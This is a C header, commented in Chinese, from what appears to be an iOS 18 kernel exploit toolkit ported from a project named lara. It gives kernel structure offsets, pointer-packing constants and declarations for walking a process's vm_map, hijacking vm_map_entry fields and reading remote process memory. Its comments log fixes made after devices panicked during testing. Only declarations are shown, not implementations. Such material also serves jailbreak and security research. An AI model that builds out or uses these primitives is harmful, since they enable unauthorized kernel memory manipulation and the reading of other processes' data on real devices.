#ifndef vmmap_h
#define vmmap_h

#include "common.h"

/*
 * 移植自 lara/kexploit/TaskRop/vm.m
 *   https://github.com/rooootdev/lara   (Ported from darksword-kexploit-fun)
 *
 * =====================================================================
 *  BUILD 28 修正（对着 lara 的 offsets.m 的 iOS 18.0 分支逐条核对过）
 * =====================================================================
 *  1) vm_map_header.links.next 与 vm_map_entry.links.next 都是 +0x08，不是 +0x00。
 *     struct vm_map_links { prev; next; start; end; }，prev 在 0x00，next 在 0x08。
 *     build27 读 +0x00 拿到的是 prev，相当于从表尾反向走，走到 header 哨兵/垃圾
 *     节点后仍然当成 entry 去解引用 —— 这就是上一版真机重启的直接原因。
 *
 *  2) off_vm_map_header_nentries = 0x20（lara offsets.m iOS18 分支确认）。
 *
 *  3) 指针压缩基址不是 0xffffffe000000000，而是 lara offsets.m 里的
 *     VM_MIN_KERNEL_ADDRESS = 0xFFFFFFDC00000000（iPhone 全系；只有 M 系列 iPad
 *     才是 0xFFFFFE0000000000）。基址错了 vm_object 会解出一个假地址，一读就 panic。
 *
 *  offsets（lara offsets.m，iOS 18.0 分支，18.1/18.4/18.6 均未覆盖这些值）：
 *    off_vm_map_hdr                        = 0x10
 *    off_vm_map_header_links_next          = 0x08
 *    off_vm_map_header_nentries            = 0x20
 *    off_vm_map_entry_links_next           = 0x08
 *    vm_map_entry.links.start / end        = 0x10 / 0x18
 *    off_vm_map_entry_vme_object_or_delta  = 0x3c
 *    off_vm_map_entry_vme_alias            = 0x40
 *    off_vm_object_vo_un1_vou_size         = 0x18
 *    off_vm_object_ref_count               = 0x28
 *    off_vm_named_entry_backing_copy       = 0x10
 *    off_vm_named_entry_size               = 0x20
 * =====================================================================
 */

/* ---------- vm_map / vm_map_entry 偏移 ---------- */
#define OFF_VM_MAP_HDR                     0x10ULL
#define OFF_VM_MAP_HDR_LINKS_NEXT          0x08ULL
#define OFF_VM_MAP_HDR_NENTRIES            0x20ULL
#define OFF_VM_ENTRY_LINKS_NEXT            0x08ULL
#define OFF_VM_ENTRY_LINKS_START           0x10ULL
#define OFF_VM_ENTRY_LINKS_END             0x18ULL
#define OFF_VM_ENTRY_OBJ_WORD              0x38ULL  /* ctx(4B) + 压缩对象指针(4B) */
#define OFF_VM_ENTRY_OBJECT_DELTA          0x3CULL
#define OFF_VM_ENTRY_OFFSET_WORD           0x40ULL  /* alias(12bit) + vme_offset(52bit) */
/* vm_map_entry 对象总长 0x50（真机 panic: zone[VM map entries] size=80）。
 * 所有对 0x38/0x40 的 32 字节读改写必须落在 0x30..0x50 这个窗口里，否则越界 panic。 */
#define OFF_VM_ENTRY_TAIL                  0x30ULL
#define ENTRY_TAIL_UNION                   0x08   /* 0x38: ctx + 压缩对象指针 */
#define ENTRY_TAIL_OFFSET                  0x10   /* 0x40: alias + vme_offset */

/* ---------- vm_object / vm_named_entry 偏移 ---------- */
#define OFF_VM_OBJECT_SIZE                 0x18ULL
#define OFF_VM_OBJECT_REFCOUNT             0x28ULL
#define OFF_VM_NAMED_ENTRY_BACKING_COPY    0x10ULL
#define OFF_VM_NAMED_ENTRY_SIZE            0x20ULL

/* ---------- 指针压缩（vm.m：VM_PAGE_PACKED_PTR_BITS / SHIFT） ---------- */
#define VM_PP_BASE                         0xFFFFFFDC00000000ULL
#define VM_PP_MAX                          0xFFFFFFFBFFFFFFFFULL
#define VM_PP_BITS                         31
#define VM_PP_SHIFT                        6
#define VM_PP_MASK52                       0x000FFFFFFFFFFFFFULL

/* ---------- 校验门限 ---------- */
#define VM_KERNEL_BASE_MIN                 0xFFFFFFDC00000000ULL
#define VM_USER_ADDR_MAX                   0x0000800000000000ULL  /* 128TB：arm64 用户态上限 */
#define VM_OBJECT_MAX_SIZE                 0x40000000ULL          /* 1GB，超过就不进写路径 */
#define VM_MAP_MAX_NENTRIES                200000U
#define VM_WALK_MAX_DEFAULT                32                     /* 每个 entry 只花 1 次内核读 */
#define VM_WALK_HARD_LIMIT                 1024
#define VM_WINDOW_MAX                      (16ULL * 1024 * 1024)  /* 单次窗口映射上限 16MB */
#define VM_READ_CHUNK                      (1ULL * 1024 * 1024)   /* vm_read_remote 每窗口 1MB */
#define VM_READ_BUDGET                     (128ULL * 1024 * 1024) /* 单次运行累计映射上限 128MB VA */
#define VM_SCAN_CHUNK                      (8ULL * 1024 * 1024)   /* 扫描时单个窗口大小 */

/* 一条 vm_map_entry 的只读快照 */
typedef struct vmentry_info {
    uint64_t entry;
    uint64_t next;
    uint64_t start;
    uint64_t end;
} vmentry_info_t;

/* vm.m 的 struct vmobj，额外带上自检字段 */
typedef struct vmobj {
    uint64_t vmAddress;      /* 目标用户态地址 */
    uint64_t address;        /* 解包出来的 vm_object 内核地址 */
    uint64_t objectOffset;   /* 目标 entry 的起点在其 vm_object 内的字节偏移（<<12 旧算法） */
    uint64_t rawOffset;      /* vme_offset 原始值，按校准后的 shift 换算才准 */
    uint64_t entryOffset;    /* 目标地址在 vm_object 内的字节偏移（mach_vm_map 用） */
    uint64_t entryAddr;      /* 命中的 vm_map_entry */
    uint64_t entryStart;
    uint64_t entryEnd;
    uint64_t objectSizeWord; /* vo_un1.vou_size 原值 */
    uint64_t refWord;        /* vm_object + 0x28 的 8 字节原值（ref_count 在低 32 位） */
    uint32_t packedRaw;      /* entry.vme_object_or_delta 原样 */
    uint32_t ctxRaw;         /* 低 32 位 ctx 位：atomic / is_sub_map / context */
    uint32_t refCount;
    bool     objectSane;     /* 解包出的指针格式合法 */
    bool     sizeUsable;     /* +0x18 读出来的像"尺寸"（而不是 union 里的 shadow/pager 指针） */
    bool     objectVerified; /* 读过 vm_object 头，ref_count 合理（size 至少不矛盾） */
} vmobj_t;

/* vm.m 的 struct vmshmem */
typedef struct vmshmem {
    uint64_t port;
    uint64_t remoteAddress;
    uint64_t localAddress;   /* 可以与 memcpy 的本地地址 */
    uint64_t localBuf;       /* 路径 A 里 mach_vm_allocate 的那块缓冲（备用读取点） */
    uint64_t mappedSize;     /* 这个窗口能连续读多少字节 */
    bool     used;
    bool     lara_path;      /* true = lara 的 named-entry + mach_vm_map 路径 */
} vmshmem_t;

/* 压缩基址自检结果 */
typedef struct vm_packcheck {
    int      samples;
    int      sane;
    uint64_t min;
    uint64_t max;
    bool     ok;
} vm_packcheck_t;

/* ---- 基础校验 ---- */
bool vm_is_kernel_ptr(uint64_t v);
bool vm_is_user_range(uint64_t start, uint64_t end);

/* ---- 指针压缩 ---- */
uint64_t vm_pack_ptr(uint64_t obj);
uint64_t vm_unpack_ptr(uint32_t packed);

/* ---- vm_map 遍历（每步都校验，单次预算可控） ---- */
int  vm_map_dump(uint64_t map, vmentry_info_t *out, int max_entries);
bool vm_map_find_entry(uint64_t map, uint64_t address, vmentry_info_t *out);
bool vm_map_find_entry_back(uint64_t map, uint64_t address, int max_steps, vmentry_info_t *out);

/* ---- 压缩基址自检：只用 entry 里的 32 位值，不解引用 vm_object ---- */
bool vm_pack_selfcheck(const vmentry_info_t *entries, int n, vm_packcheck_t *out);

/* ---- vm.m 的两个核心函数 ---- */
bool vm_getptr(uint64_t map, uint64_t address, vmobj_t *out);
bool vm_object_probe(vmobj_t *obj);
bool vm_create_shmem_with_obj(vmobj_t *obj, vmshmem_t *out);

/* ---- 回落路径：直接劫持『自己的』一条已知 entry（不 deref 未验证的 object） ---- */
bool vm_hijack_self_page(vmobj_t *obj, vmshmem_t *out);

/* ---- 一步到位：vmgetptr + 映射 ---- */
bool vm_map_remote_page(uint64_t map, uint64_t address, vmshmem_t *out);

/* ---- 多页窗口：一次 hijack 拿到 [address, address+size) 的连续可读映射 ---- */
bool vm_map_window(uint64_t map, uint64_t address, uint64_t size, vmshmem_t *out);

/* ---- 任意偏移窗口（BUILD 35）：vme_offset 单位运行期校准 ---- */
int  vm_vme_shift(void);
void vm_restore_hijacks(void);   /* BUILD 46：收尾把被改写的 entry tail 写回原值 */
bool vm_calibrate_shift(uint64_t map, uint64_t anchor, uint64_t probe_off);
bool vm_map_window_at(uint64_t map, uint64_t address, uint64_t size, vmshmem_t *out);
bool vm_read_remote_at(uint64_t map, uint64_t address, void *buf, uint64_t len);

/* ---- 任意地址任意长度读（内部按 1MB 窗口切） ---- */
bool vm_read_remote(uint64_t map, uint64_t address, void *buf, uint64_t len);
uint64_t vm_mapped_bytes(void);

/* 本轮累计的内核读次数（估算，用于守住"单次运行别上千"的底线） */
int  vm_kread_count(void);
void vm_kread_reset(void);

#endif /* vmmap_h */
